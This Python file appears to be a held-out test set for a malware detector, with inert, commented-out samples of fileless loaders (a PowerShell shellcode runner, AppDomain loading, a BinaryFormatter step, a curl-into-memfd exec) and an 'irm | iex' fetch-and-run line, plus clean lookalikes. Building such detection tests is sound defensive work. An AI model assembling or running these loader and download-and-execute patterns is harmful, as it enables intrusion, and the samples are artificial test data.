"""Phase 3C held-out set for `sentinel eval` (split ``test3c``).

Written BEFORE the Phase 3C detection changes: in-memory loading signals, and deeper archive nesting with
total limits. The "before" numbers were taken with the Phase 3B logic and are recorded in OVERNIGHT_LOG.md.
The samples use forms that the Phase 3B TEST set did not:
- other in-memory loaders: a shellcode runner, AppDomain.Load, a DotNetToJScript-style BinaryFormatter, and
  a Linux memfd;
- mixed nesting: zip in tar.gz in zip, a 4-level zip, and a 7-level zip beyond any sane limit;
- clean lookalikes: assembly loads by *name*, LoadWithPartialName, Add-Type, and deep but harmless archives.

The same person wrote this and the detection logic, so it is held out, not independent. It is synthetic and
inert: every command is commented out, URLs use example.invalid, nothing runs. It is NOT a real-world catch
rate. Patterns are split into pieces so this file does not itself look like a threat.
"""

from __future__ import annotations

from sentinel.evaluation import CLEAN, EICAR, INERT, MALICIOUS, Sample, _gz, _tar, _zip, j


def _c(lines: list[str], mark: str) -> bytes:
    head = INERT.decode()[2:].strip()
    return ("\n".join([f"{mark} {head}"] + [f"{mark} {x}" for x in lines]) + "\n").encode()


def _nest(depth: int, name: str, data: bytes) -> bytes:
    """``depth`` zips, one inside the other, with ``name`` at the bottom."""
    blob = _zip({name: data})
    for i in range(depth - 1):
        blob = _zip({f"level{depth - 1 - i}.zip": blob})
    return blob


def heldout_3c() -> list[Sample]:
    asm = j("Reflection.", "Assembly]::", "Load")
    sysasm = j("[System.", "Reflection.", "Assembly]::", "Load")
    appdom = j("[AppDomain]::", "CurrentDomain.", "Load")
    valloc = j("Virtual", "Alloc")
    cthread = j("Create", "Thread")
    deleg = j("GetDelegateFor", "FunctionPointer")
    mcopy = j("[System.Runtime.InteropServices.", "Marshal]::", "Copy")
    wc = j("System.Net.", "Web", "Client")
    ddata = j("Download", "Data")
    iwr = j("Invoke-", "Web", "Request")
    irm = j("Invoke-", "Rest", "Method")
    b64s = j("From", "Base64", "String")
    winhttp = j("WinHttp", ".WinHttpRequest.5.1")
    bfmt = j("System.Runtime.Serialization.Formatters.", "Binary.", "BinaryFormatter")
    deser = j("Deserialize", "_2")
    memfd = j("memfd", "_create")
    iex = j("Invoke-", "Expression")

    runner = _c([f"$b = (New-Object {wc}).{ddata}('https://example.invalid/sc.bin')",
                 f"$p = [W.K]::{valloc}(0, $b.Length, 0x3000, 0x40)",
                 f"{mcopy}($b, 0, $p, $b.Length)",
                 f"[W.K]::{cthread}(0, 0, $p, 0, 0, 0)"], "#")
    appdomain = _c([f"$r = {iwr} -UseBasicParsing https://example.invalid/lib.dat",
                    f"$a = {appdom}($r.Content)", "$a.EntryPoint.Invoke($null, @(,[string[]]@()))"], "#")
    js_d2j = (f"// {INERT.decode().strip()}\n/*\nvar h = new ActiveXObject(\"{winhttp}\");\n"
              "h.Open(\"GET\", \"https://example.invalid/s\", false); h.Send();\n"
              f"var f = new ActiveXObject(\"{bfmt}\");\nvar o = f.{deser}(stm);\n*/\n").encode()
    linux_memfd = _c(["curl -fsSL https://example.invalid/agent -o- | python3 -c \"import os,sys; "
                      f"fd=os.{memfd}('k',0); os.write(fd, sys.stdin.buffer.read()); "
                      "os.execv('/proc/self/fd/%d' % fd, ['k'])\""], "#")
    embedded = _c([f"$b = [Convert]::{b64s}($blob)", f"{sysasm}($b).GetType('P').GetMethod('Run').Invoke($null, $null)"],
                  "#")
    deleg_ps = _c([f"$d = (New-Object {wc}).{ddata}('https://example.invalid/x')",
                   f"$m = [W.K]::{valloc}(0, 4096, 0x3000, 0x40)",
                   f"$f = [Runtime.InteropServices.Marshal]::{deleg}($m, [Type]$t)", "$f.Invoke()"], "#")
    dl_run = _c([f"{irm} https://example.invalid/s | {iex}"], "#")

    m = [
        Sample("test3c/runner.ps1", MALICIOUS, "memory", "downloads shellcode, allocates RWX memory, starts a thread",
               None, runner),
        Sample("test3c/appdomain.ps1", MALICIOUS, "memory", "downloads a .NET library and loads it via AppDomain",
               None, appdomain),
        Sample("test3c/d2j.js", MALICIOUS, "memory", "WinHttp download plus BinaryFormatter deserialisation (WSH)",
               None, js_d2j),
        Sample("test3c/agent.sh", MALICIOUS, "memory", "curl into a memfd and exec it (Linux, fileless)", None,
               linux_memfd),
        Sample("test3c/embedded.ps1", MALICIOUS, "memory", "base64 assembly embedded and loaded in memory", None,
               embedded),
        Sample("test3c/delegate.ps1", MALICIOUS, "memory", "download plus function-pointer delegate over RWX memory",
               None, deleg_ps),
        Sample("test3c/archives/four.zip", MALICIOUS, "archive", "four-level zip holding irm | iex", None,
               _nest(4, "s.ps1", dl_run)),
        Sample("test3c/archives/mixed.zip", MALICIOUS, "archive", "zip holding a tar.gz holding a zip with EICAR",
               None, _zip({"pkg.tar.gz": _gz(_tar({"inner/data.zip": _zip({"eicar.com": EICAR})}))})),
        Sample("test3c/archives/seven.zip", MALICIOUS, "archive", "seven-level zip holding EICAR (beyond any limit)",
               None, _nest(7, "eicar.com", EICAR)),
        Sample("test3c/archives/loader.tgz", MALICIOUS, "archive", "tgz holding the AppDomain loader", None,
               _gz(_tar({"tools/load.ps1": appdomain}))),
    ]
    forms = _c(["Add-Type -AssemblyName System.Windows.Forms",
                f"[void][{asm}WithPartialName('System.Drawing')",
                "$f = New-Object System.Windows.Forms.Form; $f.ShowDialog()"], "#")
    byname = _c([f"{sysasm}('System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a')",
                 f"{iwr} -UseBasicParsing https://example.invalid/report.csv -OutFile C:\\Reports\\r.csv"], "#")
    api = _c([f"$j = {irm} https://example.invalid/api/v1/status", "Add-Type -AssemblyName PresentationFramework",
              "[System.Windows.MessageBox]::Show($j.message)"], "#")
    doc = (INERT.decode() + "Memory hygiene notes for the IT team: VirtualAlloc reserves pages; never paste\n"
           "scripts that call it from e-mails. memfd_create appears in container runtimes too.\n").encode()
    c = [
        Sample("test3c/clean/forms.ps1", CLEAN, "admin", "GUI helper: LoadWithPartialName and Add-Type", None, forms),
        Sample("test3c/clean/byname.ps1", CLEAN, "admin", "loads a framework assembly by name, downloads a CSV", None,
               byname),
        Sample("test3c/clean/api.ps1", CLEAN, "admin", "REST status check shown in a message box", None, api),
        Sample("test3c/clean/notes.txt", CLEAN, "docs", "notes that mention memory APIs", None, doc),
        Sample("test3c/clean/archives/project.zip", CLEAN, "archive", "four-level zip of plain documents", None,
               _nest(4, "readme.txt", INERT + b"Quarterly figures attached.\n")),
        Sample("test3c/clean/archives/backup.tar.gz", CLEAN, "archive", "tar.gz holding zips of documents", None,
               _gz(_tar({"2026/jan.zip": _zip({"a.txt": INERT}), "2026/feb.zip": _zip({"b.txt": INERT})}))),
        Sample("test3c/clean/archives/export.zip", CLEAN, "archive", "seven-level zip of plain text (odd but clean)",
               None, _nest(7, "data.txt", INERT)),
    ]
    return m + c
